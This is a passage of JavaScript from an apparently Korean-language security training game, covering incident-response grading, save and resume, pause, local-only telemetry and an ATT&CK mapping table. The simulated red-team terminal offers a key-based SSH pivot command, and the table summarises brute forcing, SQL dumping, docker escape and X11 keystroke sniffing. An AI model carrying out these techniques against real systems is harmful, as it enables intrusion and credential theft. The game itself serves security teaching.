    } else { ok = true; msg = `<span class="good">✅ 적용됨 — MFA(OTP) 필수 + 계정 잠금(${lockN == null ? 5 : lockN}회). 비밀번호가 맞아도 OTP 없이는 로그인 불가 — 스터핑이 근본 차단되고 정상 사용자 잠금도 최소화됩니다.</span>`; }
    byId('mfaOut').innerHTML = `<pre class="ir-rule">${esc(rule)}</pre>${msg}`;
    if (ok) irContain('mfa', '🔐 MFA 강제·계정 잠금 적용 — 스터핑을 근본 차단했어요', { src: 'wazuh', sev: 'low', k: 'normal', t: `keycloak · realm MFA required + bruteForceProtected(failureFactor=${lockN == null ? 5 : lockN}) — 비밀번호 일치해도 OTP 미제출 로그인 거부` });
  });
}
function irCheckWin() {
  const def = irDef(), ct = M.ir.contain;
  if (def.containKeys.every(k => ct[k]) && !M.won && !M.lost) winBlueIR();
}
function irGrade() {
  const av = Math.round(M.ir.availability), fp = M.ir.fp;
  const diff = (M.diff && M.diff.key) || 'normal';
  const dwell = irDwellSec(), fast = dwell <= ({ easy: 60, normal: 35, hard: 22 }[diff] || 35);
  if (av >= 95 && fp === 0 && fast) return { g: 'S', nm: 'S (완벽 — 무중단·무오탐·신속 탐지)' };    // dwell은 S↔A만 가름
  if (av >= 80) return { g: 'A', nm: 'A (양호' + (fast ? '' : ' — 탐지 지연') + ')' };
  if (av >= 55) return { g: 'B', nm: 'B (가용성 저하)' };
  return { g: 'C', nm: 'C (과차단으로 서비스 영향 큼)' };
}
function irStats() {
  const def = irDef(), ct = M.ir.contain, done = def.consoles.filter(c => ct[c.key]).map(c => c.title);
  const av = Math.round(M.ir.availability);
  const prof = M.ir.profile ? `${M.ir.profile.icon} ${M.ir.profile.nm}` : '-';
  return `⏱ ${fmtTime(elapsedMs())} · 🎭 공격자 ${prof} · 🛡️ 봉쇄 ${done.length}/${def.containKeys.length}(${done.join('·') || '없음'}) · 🔗 식별 ${irTriaged() ? '완료' : '미완'} · ⏳ 체류(탐지지연) ${irDwellSec()}s · ✅ 가용성 ${av}% · 🚨 오탐 ${M.ir.fp}회 · 🤖 공격자 적응 ${(M.ir.ai && M.ir.ai.adaptCount) || 0}회 · 📉 진행 ${Math.round(M.ir.exfil)}% · 🏅 등급 ${irGrade().nm}`;
}
function winBlueIR() {
  if (M.won) return; M.won = true; stopTimer(); if (!PVP.on) clearRun(); setDanger(false); ringTint(0x6fd49a);
  irRenderGoals();
  const drops = []; randomDrops(drops);
  const grade = irGrade();
  if (grade.g === 'S') { const tk = gainTokens('bir_nofp_' + M.def.id, 1); if (tk) drops.push({ di: '⚡', b: '통찰 토큰 +' + tk, s: '무중단·무오탐(S등급) 보너스' }); }
  persist();
  const sub = irDef().winMsg(M.ir) + `\n🏅 대응 등급: ${grade.nm} — 가용성 ${Math.round(M.ir.availability)}% · 오탐 ${M.ir.fp}회` + (grade.g === 'S' ? '' : '\n(공격은 막았지만 과차단으로 정상 사용자에게 영향이 있었어요 — 더 정밀하게 겨냥하면 S등급!)');
  finishMission('🛡️', '침해 봉쇄 성공!', sub, drops, M.def.teach, false, irStats());
}
function loseBlueIR() {
  if (M.lost || M.won) return; M.lost = true; stopTimer(); if (!PVP.on) clearRun(); setDanger(false); setRings(0); setMeter(100);
  finishMission('🏴', '침해 대응 실패…', irDef().loseMsg, [], M.def.teach, true, irStats());
}

/* ───────── 진행 저장 · 이어하기 ───────── */
const RUN_SAVE = 'ss_incident_run', RUN_V = 1;
const RUN_SKIP = new Set(['def', 'diff', 'decoys', 'pwMode', 'rcDone', 'techDone', 'beatT', 'saveT', 'answered', 'arrived', 'flagged', 't0', 'paused', 'pauseAt']);
const SAFE_NAME = /^[\w.-]{1,40}$/, SAFE_PATH = /^\/[^<>"'&]*$/;
let runBroken = false;
function clearRun() { try { localStorage.removeItem(RUN_SAVE); } catch (e) {} }
function autoSave() { M.saveT = (M.saveT || 0) + 1; if (M.saveT >= 20) { M.saveT = 0; saveRun(); } }
function runRef(def) {
  if (!def.random) return { k: 'id', id: def.id };
  if (def.side === 'blue' && def.mode === 'liveir') return { k: 'bir', seed: def.seed, type: def.irType };
  if (def.side === 'blue') return { k: 'bx', seed: def.seed, daily: !!def.daily };
  return { k: 'rx', seed: def.seed, daily: !!def.daily, code: def.code || null };
}
function defFromRef(ref) {
  if (!isObj(ref)) return null;
  if (ref.k === 'id') return [...RED, ...BLUE].find(m => m.id === ref.id) || null;
  if (typeof ref.seed !== 'string' || !/^[0-9A-Z]{1,12}$/.test(ref.seed)) return null;
  if (ref.k === 'bir') return genBlueIRCase(ref.seed, { type: ref.type });
  if (ref.k === 'bx') return genBlueCase(ref.seed, { daily: !!ref.daily });
  if (ref.k !== 'rx') return null;
  if (ref.code) { const ch = unpackChallenge(ref.code); return ch && ch.seed === ref.seed ? genCase(ch.seed, { cfg: ch.cfg, code: ch.code }) : null; }
  return genCase(ref.seed, { daily: !!ref.daily });
}
function runProgress() {
  if (M.def.side === 'red') { const g = redGoals(), i = Math.min(M.goal || 0, g.length - 1); return `목표 ${Math.min(M.goal || 0, g.length) + 1}/${g.length} · ${g[i]}`; }
  if (M.def.mode === 'liveir') { const ck = (M.ir && irDef().containKeys) || []; return `진행 ${Math.round((M.ir && M.ir.exfil) || 0)}% · 봉쇄 ${M.ir ? ck.filter(k => M.ir.contain[k]).length : 0}/${ck.length}`; }
  const st = M.def.stages; return `단계 ${M.stageI + 1}/${st.length} · ${st[M.stageI].name}`;
}
function termSnapshot() { // 터미널은 HTML이 아닌 (클래스, 텍스트) 쌍으로 저장한다
  const out = [], nodes = byId('tout').childNodes;
  for (let i = Math.max(0, nodes.length - 600); i < nodes.length; i++) {
    const n = nodes[i];
    if (n.nodeType === 3) out.push(['', n.nodeValue]); else if (n.nodeName === 'SPAN') out.push([n.className, n.textContent]);
  }
  return out;
}
function termRestore(log) {
  const ok = Array.isArray(log) ? log.filter(x => Array.isArray(x) && typeof x[0] === 'string' && typeof x[1] === 'string') : [];
  byId('tout').innerHTML = ok.map(([c, t]) => c && /^[\w -]+$/.test(c) ? `<span class="${c}">${esc(t)}</span>` : esc(t)).join('');
}
function saveRun() {
  if (!M || !M.def || M.won || M.lost || PVP.on || M.s2) return; // 시즌2는 이어하기 저장 안 함(별도 흐름)
  const st = {}; for (const k in M) if (!RUN_SKIP.has(k)) st[k] = M[k];
  st.decoys = M.decoys ? [...M.decoys] : [];
  const run = { v: RUN_V, at: Date.now(), ref: runRef(M.def), side: M.def.side, title: M.def.title, diff: M.diff.key, el: elapsedMs(), prog: runProgress(), st, log: M.def.side === 'red' ? termSnapshot() : [] };
  try { localStorage.setItem(RUN_SAVE, JSON.stringify(run)); }
  catch (e) { try { run.log = []; localStorage.setItem(RUN_SAVE, JSON.stringify(run)); } catch (e2) {} }
}
function readRun() {
  let raw; try { raw = localStorage.getItem(RUN_SAVE); } catch (e) { return null; }
  if (raw === null) return null;
  try {
    const r = JSON.parse(raw);
    if (!isObj(r) || r.v !== RUN_V || !isObj(r.ref) || !isObj(r.st) || (r.side !== 'red' && r.side !== 'blue') || !DIFFS[r.diff] || !Number.isFinite(r.el) || !Number.isFinite(r.at) || typeof r.title !== 'string') throw new Error('bad run');
    return r;
  } catch (e) { clearRun(); runBroken = true; return null; }
}
function checkRunState(st, def) { // 타입이 하나라도 어긋나면 손상으로 본다
  const num = v => Number.isFinite(v), fail = () => { throw new Error('bad state'); };
  if (!isObj(st) || !num(st.hintI || 0)) fail();
  if (def.side === 'red') {
    if (!['ext', 'int'].includes(st.phase) || !isObj(st.fs) || st.fs.t !== 'd' || !isObj(st.fs.children)) fail();
    if (typeof st.user !== 'string' || !SAFE_NAME.test(st.user) || typeof st.pwd !== 'string' || !SAFE_PATH.test(st.pwd)) fail();
    if (st.hostname != null && (typeof st.hostname !== 'string' || !SAFE_NAME.test(st.hostname))) fail();
    if (!Number.isInteger(st.goal) || st.goal < 0 || st.goal > 7 || !num(st.trace) || !num(st.rate) || !Array.isArray(st.hist) || !st.hist.every(h => typeof h === 'string')) fail();
    if (st.phase === 'ext' && (!isObj(st.targetWeb) || !Array.isArray(st.targetPorts))) fail();
    if (!Array.isArray(st.ustack || [])) fail();
  } else {
    if (!Number.isInteger(st.stageI) || st.stageI < 0 || st.stageI >= def.stages.length || !num(st.meter) || !num(st.rise)) fail();
  }
}
function renderResume() {
  const el = byId('resume'), r = readRun();
  if (runBroken) { runBroken = false; toast('이어하기 저장이 손상돼 지웠어요 — 새 작전으로 시작해요', true); }
  if (!r) { el.hidden = true; return; }
  const mins = Math.round((Date.now() - r.at) / 60000), ago = mins < 1 ? '방금' : mins < 60 ? mins + '분 전' : mins < 1440 ? Math.round(mins / 60) + '시간 전' : Math.round(mins / 1440) + '일 전';
  el.innerHTML = `<div class="rs-info"><b>⏯ 이어하기 · ${r.side === 'red' ? '🗡️' : '🛡️'} ${esc(r.title)}</b><span>${esc(DIFFS[r.diff].label)} · ${esc(String(r.prog || ''))} · ⏱ ${fmtTime(Math.max(0, r.el))}</span><small>${ago} 자동 저장 · 새 작전을 시작하면 이 저장을 덮어써요</small></div>`
    + `<div class="rs-btns"><button class="btn main" id="rsGo" type="button">이어하기 ▶</button><button class="btn" id="rsDel" type="button">저장 삭제</button></div>`;
  el.hidden = false;
  byId('rsGo').onclick = resumeRun;
  byId('rsDel').onclick = () => { if (confirm('저장된 진행을 지울까요?')) { clearRun(); renderResume(); toast('저장된 진행을 지웠어요'); } };
}
function resumeRun() {
  const r = readRun(); if (!r) { renderResume(); return; }
  try {
    const def = defFromRef(r.ref); if (!def || def.side !== r.side) throw new Error('bad ref');
    checkRunState(r.st, def);
    stopMission(); ALL_MISSIONS[def.id] = def;
    byId('lobby').hidden = true; byId('result').hidden = true;
    M = Object.assign({}, r.st, { def, diff: DIFFS[r.diff], t0: Date.now() - Math.max(0, r.el), decoys: new Set(Array.isArray(r.st.decoys) ? r.st.decoys.filter(x => typeof x === 'string') : []), pwMode: false, won: false, lost: false });
    missionChrome(def);
    if (def.side === 'red') resumeRed(r.log); else resumeBlue();
    SFX.go(); toast('⏯ 저장된 지점부터 이어서 진행해요');
  } catch (e) {
    clearRun(); openLobby(); toast('이어하기 저장이 손상돼 지웠어요 — 새 작전으로 시작해요', true);
  }
}
function resumeRed(log) {
  const m = M.def, ext = M.phase === 'ext';
  M.trace = Math.min(99, Math.max(0, M.trace));
  M.noise = Math.max(0, +M.noise || 0); M.detected = !!M.detected; M.quietTicks = 0; // 소음 상태 복원(구버전 저장 호환)
  byId('openSoc').hidden = true; byId('openTerm').hidden = false;
  if (M.net) { byId('openNet').hidden = false; renderNet(M.net); updateNet(); } else byId('openNet').hidden = true;
  updateMeterLbl(); setMeter(M.trace); renderGoals(redGoals(), M.goal); setRings(goalN() - M.goal); ringTint(0xf2b33d); updateGuide();
  byId('tin').type = 'text'; byId('tin').value = '';
  CMDS = ext ? CMDS_EXT : CMDS_INT; byId('openFiles').hidden = ext; byId('openBrowser').hidden = !ext;
  const chips = ext ? CHIPS_EXT
    : M.midChain && m.pivotData && m.pivotData.deep ? [...CHIPS_INT, `ssh -i ~/.ssh/id_rsa ${m.pivotData.deep.user}@${m.pivotData.deep.host}`]
    : M.pivot && M.onArena ? [...CHIPS_INT, `ssh ${m.start.user}@${m.pivotData.host}`] : CHIPS_INT;
  byId('chips').innerHTML = chips.map(c => `<button type="button" data-c="${c}">${c.trim()}${c.endsWith(' ') ? ' …' : ''}</button>`).join('');
  if (!ext && M.hostname && M.hostname !== 'ubuntu-arena') {
    byId('winFiles').querySelector('header span').textContent = '📁 파일 · ' + M.hostname;
    byId('winTerm').querySelector('header span').textContent = '💻 터미널 · ' + M.hostname;
  }
  termRestore(log); byId('tout').innerHTML += line('— 저장된 지점에서 이어서 진행해요 —', 'g');
  setPrompt(); if (!ext) renderFiles(M.pwd);
  openWin('winTerm'); const o = byId('tout'); o.scrollTop = o.scrollHeight;
  mTimer = setInterval(redTick, 100);
}
function resumeBlue() {
  if (M.def.mode === 'liveir') { startBlueIR(M.def); return; }  // 라이브 IR은 사고를 처음부터 다시(실시간 레이스라 중간 저장 복원 없음)
  M.meter = Math.min(99, Math.max(0, M.meter));
  byId('openFiles').hidden = true; byId('openTerm').hidden = true; byId('openSoc').hidden = false;
  if (M.net) { byId('openNet').hidden = false; renderNet(M.net); updateNet(); } else byId('openNet').hidden = true;
  byId('meterLbl').textContent = '침투도'; setMeter(M.meter); setRings(3); ringTint(0x4fb3e8);
  byId('slog').innerHTML = ''; byId('siocList').innerHTML = '';
  const iocs = Array.isArray(M.iocs) ? M.iocs.filter(i => isObj(i) && typeof i.type === 'string' && typeof i.val === 'string') : [];
  M.iocs = []; iocs.forEach(addIOC); byId('sioc').hidden = !M.iocs.length;
  openWin('winSoc'); enterStage(M.stageI); // 현재 단계의 신호를 처음부터 다시 받는다
  mTimer = setInterval(blueTick, 100);
}
document.addEventListener('visibilitychange', () => { if (document.hidden) { funnelAbandon(); if (!(M && M.s2)) { pauseGame(true); saveRun(); } } });
addEventListener('blur', () => pauseGame(true));

/* ───────── 일시정지 ───────── */
function canPause() { return !!M && !M.won && !M.lost && !M.paused && !PVP.on && byId('lobby').hidden && byId('result').hidden && byId('brief').hidden && byId('concept').hidden; }
function audioResume() { if (AU.ctx && AU.ctx.state === 'suspended') AU.ctx.resume().catch(() => {}); }
function syncPauseUI() {
  const on = RM, s = byId('pzSnd'), m = byId('pzMotion'), b = byId('motionBtn');
  s.textContent = AU.on ? '🔊 소리 켬' : '🔇 소리 끔'; s.setAttribute('aria-pressed', AU.on ? 'true' : 'false');
  m.textContent = '🎞 움직임 줄이기 ' + (on ? '켬' : '끔'); m.setAttribute('aria-pressed', on ? 'true' : 'false');
  b.setAttribute('aria-pressed', on ? 'true' : 'false'); b.title = '움직임 줄이기: ' + (on ? '켬' : '끔');
  const l = byId('motionLobby'); l.textContent = '🎞 움직임 줄이기 ' + (on ? '켬' : '끔'); l.setAttribute('aria-pressed', on ? 'true' : 'false');
}
function pauseGame(auto) {
  if (!canPause()) return;
  M.paused = true; M.pauseAt = Date.now(); stopTimer(); laterPause();
  const a = document.activeElement; if (a && a.blur) a.blur();
  byId('pzWhy').textContent = auto ? '다른 창이나 탭으로 이동해서 자동으로 멈췄어요. 준비되면 계속하세요.' : '작전을 멈췄어요. 준비되면 계속하세요.';
  syncPauseUI(); byId('toast').hidden = true; byId('pauseModal').hidden = false;
  if (AU.ctx && AU.ctx.state === 'running') AU.ctx.suspend().catch(() => {});
  saveRun(); setTimeout(() => { if (M && M.paused) byId('pzGo').focus(); }, 0);
}
function resumeGame() {
  if (!M || !M.paused) return;
  M.t0 += Date.now() - M.pauseAt; M.paused = false; M.pauseAt = 0;
  byId('pauseModal').hidden = true; laterResume(); audioResume();
  stopTimer(); mTimer = setInterval(M.def.side === 'red' ? redTick : blueTick, 100);
  if (M.def.side === 'red' && !byId('winTerm').hidden) focusTin();
}
byId('pauseBtn').addEventListener('click', () => { if (PVP.on) return toast('온라인 대전은 일시정지할 수 없어요', true); pauseGame(false); });
byId('pzGo').addEventListener('click', resumeGame);
byId('pzRetry').addEventListener('click', () => { if (!M) return; const def = M.def; logRun('quit'); funnelRestart('retry'); audioResume(); clearRun(); stopMission(); pending = def; beginMission(); });
byId('pzQuit').addEventListener('click', quitMission);
byId('pzSnd').addEventListener('click', toggleSound);
byId('pzMotion').addEventListener('click', () => SSKit.setReduced(!RM));
byId('motionBtn').addEventListener('click', () => SSKit.setReduced(!RM));
byId('motionLobby').addEventListener('click', () => SSKit.setReduced(!RM));
SSKit.onMotion(v => { RM = v; syncPauseUI(); });
addEventListener('keydown', e => { if (e.key !== 'Escape' || !M) return; if (M.paused) { e.preventDefault(); resumeGame(); } else if (canPause()) { e.preventDefault(); pauseGame(false); } });

/* ───────── 플레이 기록 ───────── */
const LOG_KEY = 'ss_log_incident';
const LOG_OPT = { diffLabel: { easy: '쉬움', normal: '보통', hard: '어려움' }, diffOrder: ['easy', 'normal', 'hard'], modeLabel: { story: '단계 작전', random: '랜덤 사건', daily: '오늘의 사건', challenge: '도전장', pvp: '온라인 대전' } };
/* ───────── 참여 깔때기 텔레메트리 (로컬 전용) ─────────
   완료 기록(SSKit.log)과 별개로 진입·첫선택·결과·재시작·중도이탈을 이 브라우저에만 기록한다.
   네트워크 전송·외부 서비스 없음. 리뷰 반영: 페이지 이탈을 모두 '자발적 포기'로 보지 않고
   '중도 이탈(미완)'로만 남긴다. 모든 훅은 추가 전용 + try/catch로 게임플레이에 영향 없음.
   ※ 같은 패턴을 아레나(arena.html)에도 거울처럼 넣을 수 있음(이 PR 범위 밖, 별도 작업). */
const FUNNEL_KEY = 'ss_incident_funnel', FUNNEL_CAP = 300;
function funnelRead() { try { const a = JSON.parse(localStorage.getItem(FUNNEL_KEY) || '[]'); return Array.isArray(a) ? a : []; } catch (e) { return []; } }
function funnelAdd(ev) { try { const a = funnelRead(); a.push(Object.assign({ t: Date.now() }, ev)); while (a.length > FUNNEL_CAP) a.shift(); localStorage.setItem(FUNNEL_KEY, JSON.stringify(a)); } catch (e) {} }
function missionMode(d) { return (PVP.on || PVP.seed) ? 'pvp' : d.challenge ? 'challenge' : d.daily ? 'daily' : d.random ? 'random' : 'story'; }
function funnelType(d) { return (d && (d.irType || (d.sol && d.sol.extPath) || (d.extPhase && d.extPhase.attackPath))) || ''; }
function funnelEnter() { try { if (!M || !M.def) return; const id = Date.now().toString(36) + Math.random().toString(36).slice(2, 6); M._funnel = { id, enterTs: Date.now(), first: false, resolved: false, abandoned: false }; funnelAdd({ ev: 'enter', id, mode: missionMode(M.def), side: M.def.side, diff: M.diff && M.diff.key, type: funnelType(M.def) }); } catch (e) {} }
function funnelFirst(kind) { try { if (!M || !M._funnel || M._funnel.first) return; M._funnel.first = true; funnelAdd({ ev: 'first_action', id: M._funnel.id, kind: kind, timeToFirstMs: Date.now() - M._funnel.enterTs }); } catch (e) {} }
function funnelResult(result) { try { if (!M || !M._funnel || M._funnel.resolved) return; M._funnel.resolved = true; funnelAdd({ ev: 'result', id: M._funnel.id, result: result, dur: Math.round((Date.now() - M._funnel.enterTs) / 1000) }); } catch (e) {} }
function funnelRestart(kind) { try { funnelAdd({ ev: 'restart', kind: kind || 'retry' }); } catch (e) {} }
// 중도 이탈: 진행 중(미해결·미승패)인 미션에서 페이지가 숨겨지거나 떠날 때 '미완'으로 1회만 기록.
// 'abandoned' 플래그로 중복 방지, 정상 종료(resolved/won/lost)는 제외 → 완료 후 이탈은 세지 않음.
function funnelAbandon() { try { if (!M || !M._funnel || M._funnel.resolved || M._funnel.abandoned || M.won || M.lost) return; M._funnel.abandoned = true; funnelAdd({ ev: 'abandon', id: M._funnel.id, mode: missionMode(M.def), side: M.def.side, diff: M.diff && M.diff.key, note: '중도 이탈(미완)' }); } catch (e) {} }
function funnelSummary(list) {
  const s = { enters: 0, firstTimes: [], results: 0, wins: 0, loses: 0, quits: 0, abandons: 0, netAbandons: 0, restarts: 0 };
  // 중도 이탈을 '미완료 드롭아웃'으로 정직하게 집계하기 위해 시도(id)별로 결과/이탈 발생을 추적한다.
  // 탭 전환 등으로 중간에 숨겨졌다가 돌아와 완료한 시도는 drop-out이 아니므로 netAbandons에서 제외한다.
  const resolvedIds = new Set(), abandonedIds = new Set();
  (list || []).forEach(e => {
    if (!e || !e.ev) return;
    if (e.ev === 'enter') s.enters++;
    else if (e.ev === 'first_action') { if (Number.isFinite(e.timeToFirstMs)) s.firstTimes.push(e.timeToFirstMs); }
    else if (e.ev === 'result') { s.results++; if (e.id != null) resolvedIds.add(e.id); if (e.result === 'win') s.wins++; else if (e.result === 'lose') s.loses++; else if (e.result === 'quit') s.quits++; }
    else if (e.ev === 'abandon') { s.abandons++; if (e.id != null) abandonedIds.add(e.id); }
    else if (e.ev === 'restart') s.restarts++;
  });
  // 순수 드롭아웃 = 이탈했고 끝내 어떤 결과도 남기지 않은 시도. (완료 후 이탈, 재방문 완료는 제외)
  abandonedIds.forEach(id => { if (!resolvedIds.has(id)) s.netAbandons++; });
  const ft = s.firstTimes.slice().sort((a, b) => a - b);
  s.firstMedianMs = ft.length ? (ft.length % 2 ? ft[(ft.length - 1) / 2] : Math.round((ft[ft.length / 2 - 1] + ft[ft.length / 2]) / 2)) : null;
  s.firstAvgMs = ft.length ? Math.round(ft.reduce((a, b) => a + b, 0) / ft.length) : null;
  return s;
}
function funnelCsv(list) {
  const head = 'attemptId,event,mode,side,diff,type,ts,timeToFirstMs,result,dur,kind';
  const q = v => { const x = v == null ? '' : String(v); return /[",\n]/.test(x) ? '"' + x.replace(/"/g, '""') + '"' : x; };
  const rows = (list || []).filter(e => e && typeof e === 'object').map(e => [e.id, e.ev, e.mode, e.side, e.diff, e.type, e.t, e.timeToFirstMs, e.result, e.dur, e.kind].map(q).join(','));
  return head + '\n' + rows.join('\n');
}
function funnelSummaryHtml() {
  const s = funnelSummary(funnelRead());
  if (!s.enters && !s.results) return '';
  const sec = ms => ms == null ? '—' : (ms / 1000).toFixed(1) + 's';
  return `<div class="funnel-sum"><b>🔎 참여 깔때기 (로컬 전용)</b><span>진입 ${s.enters} · 첫 선택까지 중앙값 ${sec(s.firstMedianMs)}(평균 ${sec(s.firstAvgMs)}) · 완료 ${s.results}(승 ${s.wins}/패 ${s.loses}/중단 ${s.quits}) · 미완 이탈 ${s.netAbandons}${s.abandons > s.netAbandons ? ` (중간 이탈 ${s.abandons}회 중 복귀 완료 ${s.abandons - s.netAbandons})` : ''} · 자발적 재시작 ${s.restarts}</span></div>`;
}
function logRun(result) {
  funnelResult(result);
  if (!M || !M.def || !M.diff) return; const d = M.def;
  const mode = missionMode(d);
  const n = d.stages ? d.stages.length : 0, done = result === 'win' ? n : Math.min(M.stageI || 0, n);
  const note = d.side === 'red' ? `명령 ${M.cmds || 0} · 소음 ${M.errs || 0} · 힌트 ${M.hintI || 0}` : `단계 ${done}/${n} · 오탐 ${M.fp || 0} · 오판 ${M.wrong || 0} · 힌트 ${M.hintI || 0}`;
  const e = SSKit.log.add(LOG_KEY, { mode, diff: M.diff.key, side: d.side, label: d.title, result, dur: elapsedMs() / 1000, note });
  // 카드 스튜디오로 넘길 결과 화면: 3D 작전실을 다시 그린 직후 찍고, 그 위에 터미널 글자를 직접 그린다(터미널은 HTML이라 그냥은 안 찍힌다)
  if (e && renderer) { SSKit.snapshot(e.at, () => { renderer.render(scene, camera); return byId('stage'); }, (g, w, h) => drawCardOverlay(g, w, h, d.title)); SSKit.hl.freeze(e.at); }
}
function drawCardOverlay(g, w, h, title) {
  const k = w / 1600, lines = (byId('tout').textContent || '').replace(/\r/g, '').split('\n').map(l => l.replace(/\s+$/, '')).filter((l, i, a) => l || (i > 0 && a[i - 1])).slice(-18);
  g.save();
  g.font = `400 ${Math.round(34 * k)}px "Black Han Sans","IBM Plex Sans KR",sans-serif`; g.fillStyle = '#f1ede4'; g.textBaseline = 'top';
  g.shadowColor = 'rgba(0,0,0,.7)'; g.shadowBlur = 12 * k; g.fillText(String(title || '').slice(0, 40), 40 * k, 34 * k); g.shadowBlur = 0;
  if (lines.length) {
    const pw = Math.round(w * 0.46), ph = Math.round(h * 0.78), px = w - pw - Math.round(36 * k), py = Math.round(h * 0.13), r = 14 * k, lh = Math.round(24 * k);
    g.fillStyle = 'rgba(10,14,20,.92)'; g.beginPath(); g.moveTo(px + r, py); g.arcTo(px + pw, py, px + pw, py + ph, r); g.arcTo(px + pw, py + ph, px, py + ph, r); g.arcTo(px, py + ph, px, py, r); g.arcTo(px, py, px + pw, py, r); g.fill();
    g.strokeStyle = 'rgba(241,237,228,.18)'; g.lineWidth = Math.max(1, 1.5 * k); g.stroke();
    g.fillStyle = '#9aa3b2'; g.font = `500 ${Math.round(17 * k)}px "IBM Plex Mono",ui-monospace,monospace`; g.fillText('kali: ~', px + 18 * k, py + 14 * k);
    g.font = `400 ${Math.round(17 * k)}px "IBM Plex Mono",ui-monospace,monospace`;
    const maxW = pw - 36 * k; let y = py + 52 * k;
    for (const l of lines.slice(-Math.floor((ph - 66 * k) / lh))) {
      let t = l.replace(/(?<![\d.])\d{1,3}(?:\.\d{1,3}){3}(?![\d.])/g, '•••.•••.•••.•••');   // 카드로 나가는 그림에는 IP를 자동으로 가린다(움직이는 장면은 가림 사각형으로 따라잡을 수 없다)
      while (t && g.measureText(t).width > maxW) t = t.slice(0, -1);
      g.fillStyle = /^[┌└]|\$\s|@kali/.test(l) ? '#6fd49a' : /open|성공|root/i.test(l) ? '#f2b33d' : '#dfe6ef';
      g.fillText(t, px + 18 * k, y); y += lh;
    }
  }
  g.restore();
}
function openRec() { const list = SSKit.log.read(LOG_KEY); byId('recBody').innerHTML = SSKit.recordsHtml(list, LOG_OPT); try { byId('funnelSummary').innerHTML = funnelSummaryHtml(); } catch (e) {} const fn = funnelRead(); if (byId('recFunnelCsv')) byId('recFunnelCsv').disabled = !fn.length; byId('recCsv').disabled = byId('recClear').disabled = byId('recCard').disabled = !list.length; byId('recModal').hidden = false; byId('recX').focus(); }
byId('recBtn').addEventListener('click', openRec);
byId('recX').addEventListener('click', () => { byId('recModal').hidden = true; });
byId('recCard').addEventListener('click', () => { SSKit.openCard(LOG_KEY, 'incident', LOG_OPT); });
byId('rCard').addEventListener('click', () => { SSKit.openCard(LOG_KEY, 'incident', LOG_OPT); });
byId('recCsv').addEventListener('click', () => { const list = SSKit.log.read(LOG_KEY); if (list.length) SSKit.log.download('spear-shield-incident-records.csv', SSKit.log.csv(list, LOG_OPT)); });
byId('recClear').addEventListener('click', () => { if (!confirm('사건 조사실 플레이 기록을 모두 지울까요? (참여 깔때기 기록도 함께 지워져요)')) return; SSKit.log.clear(LOG_KEY); try { localStorage.removeItem(FUNNEL_KEY); } catch (e) {} openRec(); });
byId('recFunnelCsv').addEventListener('click', () => { const fn = funnelRead(); if (fn.length) SSKit.log.download('spear-shield-incident-funnel.csv', funnelCsv(fn)); });
syncPauseUI();
addEventListener('pagehide', () => { funnelAbandon(); saveRun(); });

/* ───────── 보상 공통 ───────── */
function dropOf(id) { return { di: ITEMS[id].ic, b: ITEMS[id].nm + ' 획득', s: ITEMS[id].ds }; }
function codexDrop(id) { const e = CODEX[id]; if (!e) return { di: '📖', b: '배운 것', s: '' }; return { di: '📖', b: '배운 것: ' + e.nm, s: e.c }; }
function checkCrown(drops) { if (Object.keys(G.cleared).length >= (RED.length + BLUE.length) && unlock(G.items, 'crown')) drops.push(dropOf('crown')); }
// ── 깊은 AAR: 명령 → ATT&CK 매핑(창 타임라인용) ──
const AAR_DB = {
  nmap: { tag: 'T1046', title: '네트워크 서비스 스캔', desc: 'nmap으로 포트·서비스를 스캔했어요. -sV로 버전 탐지, -sS로 스텔스 SYN 스캔이 가능합니다.' },
  masscan: { tag: 'T1046', title: '대량 포트 스캔', desc: 'masscan으로 빠르게 포트를 훑었어요 — 매우 시끄럽습니다.' },
  nikto: { tag: 'T1595', title: '웹 취약점 스캔', desc: 'nikto로 웹 서버의 알려진 취약점을 탐색했어요. .env 노출, 디버그 엔드포인트 등이 발견될 수 있습니다.' },
  gobuster: { tag: 'T1083', title: '디렉터리 열거', desc: 'gobuster로 숨겨진 URL 경로를 사전 대입했어요. /backup/, /admin/, /.git/ 등이 흔한 발견입니다.' },
  dirb: { tag: 'T1083', title: '디렉터리 열거', desc: 'dirb로 웹 경로를 사전 대입했어요.' },
  whatweb: { tag: 'T1595', title: '웹 스택 식별', desc: 'whatweb으로 서버·프레임워크·CMS를 식별했어요.' },
  curl: { tag: 'T1552.001', title: '파일 속 자격증명', desc: 'curl로 웹 콘텐츠를 확인했어요. .env·백업에서 평문 자격증명이 노출되는 경우가 많습니다.' },
  wget: { tag: 'T1552.001', title: '파일 수집', desc: 'wget으로 노출된 파일을 내려받았어요.' },
  sqlmap: { tag: 'T1190', title: 'SQL Injection', desc: 'sqlmap으로 SQLi를 자동화해 DB를 덤프했어요 — WAF 시그니처에 걸릴 수 있습니다.' },
  hydra: { tag: 'T1110', title: '무차별 대입', desc: 'hydra로 온라인 비밀번호 공격을 수행했어요. fail2ban이 반복 실패를 차단할 수 있습니다.' },
  ssh: { tag: 'T1021.004', title: '원격 접속(SSH)', desc: 'SSH로 원격 접속했어요. 웹에서 유출된 자격증명의 재사용이 주요 공격 벡터입니다.' },
  searchsploit: { tag: 'T1588.006', title: '익스플로잇 검색', desc: 'searchsploit으로 알려진 취약점을 검색했어요.' },
  sudo: { tag: 'T1548.003', title: 'sudo 권한 남용', desc: 'sudo -l로 허용된 명령을 확인했어요. GTFOBins에 sudo 우회 기법이 정리되어 있습니다.' },
  su: { tag: 'T1078', title: '유효 계정', desc: 'su로 사용자를 전환했어요. 서비스 간 비밀번호 재사용이 흔한 취약점입니다.' },
  find: { tag: 'T1083', title: '파일 탐색', desc: 'find로 SUID 바이너리 등을 탐색했어요. SUID가 설정된 바이너리는 root 권한으로 실행됩니다.' },
  docker: { tag: 'T1611', title: '컨테이너 탈출', desc: 'docker 그룹 소속이면 root급 접근이 가능해요. 호스트 FS를 마운트하면 모든 파일을 읽을 수 있습니다.' },
  xwd: { tag: 'T1113', title: '화면 캡처', desc: 'xwd로 X11 화면을 원격 캡처했어요. xhost+이면 대상 디스플레이를 그대로 볼 수 있습니다.' },
  xspy: { tag: 'T1056.001', title: '키 입력 도청', desc: 'xspy로 X11 키 입력을 스니핑했어요. 비밀번호가 평문으로 캡처됩니다. 대책: Wayland 전환.' },
  tcpdump: { tag: 'T1040', title: '네트워크 스니핑', desc: 'tcpdump로 네트워크 패킷을 캡처했어요. 평문 프로토콜의 자격증명이 노출될 수 있습니다.' },
